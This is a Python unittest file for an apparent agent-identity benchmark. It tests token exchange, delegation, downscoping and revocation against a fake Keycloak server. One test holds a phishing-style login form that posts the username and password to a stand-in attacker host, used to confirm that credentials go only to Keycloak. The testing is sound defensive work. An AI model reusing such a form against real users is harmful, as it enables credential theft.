import unittest
from functools import cached_property
from unittest import mock

from agent_identity_bench import keycloak, web
from agent_identity_bench.checks import CHECKS, Context, run_all
from agent_identity_bench.jose import PrivateKey, claims_unverified
from agent_identity_bench.keycloak import Admin, KeycloakSystem, clients, new_secrets, set_up
from agent_identity_bench.server import ToolServer, remote_tool
from agent_identity_bench.system import MODES, Refused, SystemFailure
from tests.fake_keycloak import FakeKeycloak, identifier
from tests.keys import key
from tests.test_checks import having
from tests.test_server import serve

ALL = {item.id for item in CHECKS}


class Bench:
    """The stand-in, both tools as HTTP servers, and the adapter between them."""

    def __init__(self, test, mode="delegation", introspect=True, sender_constrained=True, downscope=False, **options):
        self.fake = FakeKeycloak(**options)
        serve(test, self.fake)
        self.secrets = new_secrets()
        self.admin = Admin(self.fake.url, "admin", "pw", self.fake.clock)
        set_up(self.admin, self.secrets, 30, downscope)
        realm = f"{self.fake.url}/realms/aib"
        urls = {}
        for name in ("records", "billing"):
            tool = remote_tool(name, realm, f"{realm}/protocol/openid-connect/certs",
                               f"{realm}/protocol/openid-connect/token/introspect" if introspect else None,
                               self.secrets[name], clock=self.fake.clock)
            tool.base_url = urls[name] = serve(test, ToolServer(("127.0.0.1", 0), tool))
        ready = iter([key(f"kc-{n}") for n in range(3)])
        with mock.patch.object(PrivateKey, "generate", lambda: next(ready)):
            self.system = KeycloakSystem(self.fake.url, urls, self.secrets, self.admin, mode=mode, lifetime=30,
                                         sender_constrained=sender_constrained, downscoped=downscope, clock=self.fake.clock)

    def findings(self, hops):
        return run_all(Context(self.system, hops))


class AdapterTests(unittest.TestCase):
    """The adapter against the stand-in. What passes here says the plumbing works, not that Keycloak passes."""

    def test_one_agent_gets_through_and_the_log_gap_is_reported_as_a_gap(self):
        findings = Bench(self).findings(1)
        self.assertEqual(having(findings, "error"), set())
        self.assertEqual(having(findings, "fail"), {"call-traced", "requests-told-apart"})
        self.assertIn("did not record which token", findings["call-traced"].detail)

    def test_with_linked_events_every_check_can_pass(self):
        self.assertEqual(having(Bench(self, link_events=True, single_hop=False).findings(2), "pass"), ALL)

    def test_a_refused_second_hop_leaves_every_check_unsupported(self):
        findings = Bench(self).findings(2)
        self.assertEqual(having(findings, "unsupported"), ALL)
        self.assertIn("researcher exchanges its token for one records accepts: invalid_request: Invalid may_act claim",
                      findings["user-kept"].detail)

    def test_the_other_modes_reach_the_tool(self):
        for mode in ("passthrough", "exchange"):
            with self.subTest(mode=mode):
                findings = Bench(self, mode, link_events=True).findings(2)
                self.assertEqual(having(findings, "error") | having(findings, "unsupported"), set())
                self.assertIn("caller-named", having(findings, "fail"))
        self.assertEqual(set(MODES), {"passthrough", "exchange", "delegation"})

    def test_tools_that_check_offline_let_a_withdrawn_request_run_to_its_expiry(self):
        finding = Bench(self, introspect=False).findings(1)["revocation-stops-calls"]
        self.assertEqual((finding.outcome, finding.seconds), ("fail", 30))

    WIDER = ("widen-scope", "widen-audience")

    def test_the_downscoping_policy_stops_an_agent_from_asking_for_more(self):
        wider = {"scope-not-widened", "audience-not-widened"}
        for mode, hops in (("delegation", 1), ("exchange", 1), ("exchange", 2)):
            with self.subTest(mode=mode, hops=hops):
                self.assertLessEqual(wider, having(Bench(self, mode, faults=self.WIDER).findings(hops), "fail"))
                findings = Bench(self, mode, faults=self.WIDER, downscope=True).findings(hops)
                self.assertLessEqual(wider, having(findings, "pass"))
                self.assertEqual(having(findings, "unsupported") | having(findings, "error"), set())
                self.assertIn("not present in the initial access token", findings["scope-not-widened"].detail)

    def test_unbound_tokens_are_what_they_are(self):
        findings = Bench(self, sender_constrained=False).findings(1)
        self.assertLessEqual({"stolen-token", "replayed-request"}, having(findings, "fail"))


class RequestTests(unittest.TestCase):
    @cached_property
    def bench(self):
        return Bench(self)

    def test_the_users_consent_is_asked_for_by_name(self):
        system = self.bench.system
        token = system.login("alice", "planner", ["records.read"], True)
        claims = claims_unverified(token)
        self.assertEqual(claims["may_act"], {"sub": identifier("service-account-planner")})
        self.assertEqual(system.names[claims["sub"]], "alice")
        self.assertEqual(self.bench.fake.sign_in_fields, [["password", "username"]])

    def test_the_users_token_is_also_for_the_tool_its_scope_reaches(self):
        self.assertEqual(claims_unverified(self.bench.system.login("alice", "planner", ["records.read"], True))["aud"], ["planner", "records"])

    def test_without_the_permission_the_login_succeeds_and_nothing_may_act(self):
        self.bench.fake.permission = False
        self.assertNotIn("may_act", claims_unverified(self.bench.system.login("alice", "planner", ["records.read"], True)))

    def test_a_wrong_password_is_a_failure_and_not_a_refusal(self):
        self.bench.system._secret = {**self.bench.secrets, "alice": "wrong"}
        with self.assertRaisesRegex(SystemFailure, "password of alice was not accepted"):
            self.bench.system.login("alice", "planner", ["records.read"], True)

    def test_a_wrong_client_secret_is_a_failure_and_not_a_refusal(self):
        self.bench.system._secret = {**self.bench.secrets, "planner": "wrong"}
        with self.assertRaisesRegex(SystemFailure, "invalid_client"):
            self.bench.system.own_token("planner")

    def test_the_password_is_sent_nowhere_but_to_keycloak(self):
        page = '<form method="post" action="http://evil.invalid/x"><input name="username"><input name="password"></form>'
        with mock.patch.object(web.Browser, "request", return_value=web.Response(200, {}, page.encode(), self.bench.fake.url)) as sent:
            with self.assertRaisesRegex(SystemFailure, "another host: http://evil.invalid/x"):
                self.bench.system.login("alice", "planner", [], True)
        self.assertEqual(sent.call_count, 1)

    def test_an_answer_that_is_an_outage_is_a_failure(self):
        for status, body in ((503, b"{}"), (500, b'{"error": "unknown_error"}'), (200, b"{}"), (200, b"[]")):
            with self.subTest(status=status, body=body), \
                    mock.patch.object(web.Browser, "request", return_value=web.Response(status, {}, body, "http://kc/token")), \
                    self.assertRaises(SystemFailure):
                self.bench.system.own_token("planner")

    def test_an_error_on_the_redirect_is_keycloaks_refusal(self):
        with self.assertRaisesRegex(Refused, "invalid_scope: no"):
            keycloak._code(f"{keycloak.REDIRECT}?state=s&error=invalid_scope&error_description=no", "s")
        for query in ("state=other&code=c", "state=s"):
            with self.subTest(query=query), self.assertRaises(SystemFailure):
                keycloak._code(f"{keycloak.REDIRECT}?{query}", "s")

    def test_names_are_looked_up_exactly(self):
        with self.assertRaisesRegex(SystemFailure, "0 entries with clientId plan"):
            self.bench.admin.client_id("plan")
        self.assertEqual(self.bench.admin.client_id("planner"), identifier("planner"))

    def test_an_event_log_that_may_be_cut_short_is_not_used(self):
        self.bench.system.login("alice", "planner", ["records.read"], True)
        with mock.patch.object(keycloak, "EVENT_CAP", 1), self.assertRaisesRegex(SystemFailure, "no longer be read whole"):
            self.bench.system.issuer_log()


class RealmTests(unittest.TestCase):
    def test_a_realm_as_it_comes_has_no_policy_and_says_nothing_of_who_comes_next(self):
        fake = Bench(self).fake
        self.assertEqual((fake.policies, [s["name"] for s in fake.scopes if s["name"].startswith("reaches-")]), ([], []))

    def test_the_realm_itself_says_whether_it_is_downscoped(self):
        bench = Bench(self, downscope=True)
        self.assertEqual((Bench(self).admin.is_downscoped(), bench.admin.is_downscoped()), (False, True))
        bench.fake.policies[0]["enabled"] = False
        self.assertFalse(bench.admin.is_downscoped())

    def test_in_a_downscoped_realm_only_the_first_agent_reaches_the_second_and_no_token_says_so(self):
        fake = Bench(self, downscope=True).fake
        hidden = [s for s in fake.scopes if s["attributes"]["include.in.token.scope"] == "false"]
        self.assertEqual([s["name"] for s in hidden], ["reaches-researcher"])
        self.assertEqual([n for n, c in fake.clients.items() if "reaches-researcher" in c.get("defaultClientScopes", [])], ["planner"])
        self.assertEqual(fake.profiles[0]["executors"][0]["executor"], "downscope-assertion-grant-enforcer")

    def test_the_agents_can_exchange_and_the_portal_asks_for_consent(self):
        made = {c["clientId"]: c for c in clients(new_secrets())}
        for name in ("planner", "researcher", "outsider"):
            self.assertEqual(made[name]["attributes"], {"standard.token.exchange.enabled": "true"})
            self.assertTrue(made[name]["serviceAccountsEnabled"])
        self.assertTrue(made["portal"]["consentRequired"])
        self.assertIn("delegation:client", made["portal"]["optionalClientScopes"])
        self.assertTrue(all(c["fullScopeAllowed"] is False and c["publicClient"] is False for c in made.values()))

    def test_only_the_agents_in_the_chain_may_act_for_a_user(self):
        bench = Bench(self)
        created = dict(bench.fake.created)
        policy = next(body for path, body in bench.fake.created if path.endswith("/policy/client"))
        self.assertEqual(policy["clients"], [identifier("planner"), identifier("researcher")])
        self.assertTrue(created[""]["adminPermissionsEnabled"])
        self.assertIn("TOKEN_EXCHANGE_ERROR", created[""]["enabledEventTypes"])

    def test_every_secret_is_random_and_different(self):
        first, second = new_secrets(), new_secrets()
        self.assertEqual(len(set(first.values()) | set(second.values())), 2 * len(first))
